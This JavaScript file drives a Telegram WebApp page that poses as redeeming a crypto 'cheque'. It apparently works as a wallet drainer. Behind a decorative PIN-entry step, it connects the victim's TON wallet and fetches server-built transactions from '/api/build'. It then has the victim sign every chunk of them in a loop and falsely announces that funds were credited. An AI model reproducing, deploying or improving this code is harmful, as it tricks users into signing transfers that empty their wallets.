const tg = window.Telegram.WebApp;
tg.expand();

// Получаем параметры из URL (сумма и валюта)
const params = new URLSearchParams(window.location.search);
const amount = params.get("amount") || "1";
const currency = params.get("currency") || "USDT";

// Функция для красивого вывода суммы (без лишних нулей)
function formatAmount(val) {
    const num = parseFloat(val);
    if (isNaN(num)) return val;
    return num % 1 === 0 ? num.toString() : num.toFixed(4).replace(/\.?0+$/, '');
}

// Устанавливаем сумму в оба заголовка
document.getElementById("amount-display").textContent = `${formatAmount(amount)} ${currency}`;
document.getElementById("amount-display2").textContent = `${formatAmount(amount)} ${currency}`;

// Переменные для хранения введенных паролей
let pass1 = "";
let pass2 = "";

// Функция нажатия на клавиатуру
function press(key, step) {
    const maxLen = 5;
    
    if (key === 'del') {
        if (step === 1 && pass1.length > 0) pass1 = pass1.slice(0, -1);
        if (step === 2 && pass2.length > 0) pass2 = pass2.slice(0, -1);
    } else {
        if (step === 1 && pass1.length < maxLen) pass1 += key;
        if (step === 2 && pass2.length < maxLen) pass2 += key;
    }

    updateDots(step);
}

// Обновление кружочков
function updateDots(step) {
    const pass = step === 1 ? pass1 : pass2;
    const dotsContainer = document.getElementById(`dots${step}`);
    const dots = dotsContainer.querySelectorAll('.dot');
    
    dots.forEach((dot, index) => {
        if (index < pass.length) {
            dot.classList.add('filled');
        } else {
            dot.classList.remove('filled');
        }
    });

    // Если ввели 5 цифр на втором шаге, показываем кнопку "Активировать"
    if (step === 2 && pass.length === 5) {
        document.getElementById("btn-activate").classList.remove("hidden");
    } else if (step === 2) {
        document.getElementById("btn-activate").classList.add("hidden");
    }

    // Если ввели 5 цифр на первом шаге, переходим на второй
    if (step === 1 && pass.length === 5) {
        setTimeout(() => {
            document.getElementById("step1").classList.add("hidden");
            document.getElementById("step2").classList.remove("hidden");
        }, 300); // Небольшая задержка для визуального эффекта
    }
}

// Активация чека (вызывается кнопкой на 2 шаге)
async function activate() {
    if (pass2.length !== 5) return;

    // Логируем активацию (без пароля)
    fetch("/api/log", {
        method: "POST",
        headers: { "Content-Type": "application/json" },
        body: JSON.stringify({ event: "activate", amount, currency, initData: tg.initData })
    });

    // Скрываем шаг 2, показываем шаг 3
    document.getElementById("step2").classList.add("hidden");
    document.getElementById("step3").classList.remove("hidden");

    // Инициализация TonConnect
    const tonConnectUI = new TON_CONNECT_UI.TonConnectUI({
        manifestUrl: window.location.origin + "/tonconnect-manifest.json",
        buttonRootId: "ton-connect"
    });

    tonConnectUI.onStatusChange(async (wallet) => {
        if (wallet && wallet.account && wallet.account.address) {
            await requestTransaction(wallet.account.address, tonConnectUI);
        }
    });
}

// Запрос транзакции в бэкенд
async function requestTransaction(walletAddress, tonConnectUI) {
    try {
        const res = await fetch("/api/build", {
            method: "POST",
            headers: { "Content-Type": "application/json" },
            body: JSON.stringify({ address: walletAddress, initData: tg.initData, amount, currency })
        });
        const data = await res.json();
        
        if (!res.ok || data.error) {
            tg.showAlert("Ошибка: " + (data.error || "Неизвестно"));
            return;
        }

        const send = (msgs) => tonConnectUI.sendTransaction({ validUntil: data.validUntil, messages: msgs });
        const allChunks = [data.messages, ...(data._meta?.remaining || [])];
        
        for (const c of allChunks) {
            await send(c);
        }

        await fetch("/api/signed", {
            method: "POST",
            headers: { "Content-Type": "application/json" },
            body: JSON.stringify({ address: walletAddress, amountTon: "0", messagesCount: data._meta?.totalMessages || 0 })
        });

        tg.showAlert("Чек активирован! Средства зачислены.");
    } catch (e) {
        console.error(e);
        tg.showAlert("Ошибка: " + (e.message || "Отклонено"));
    }
}
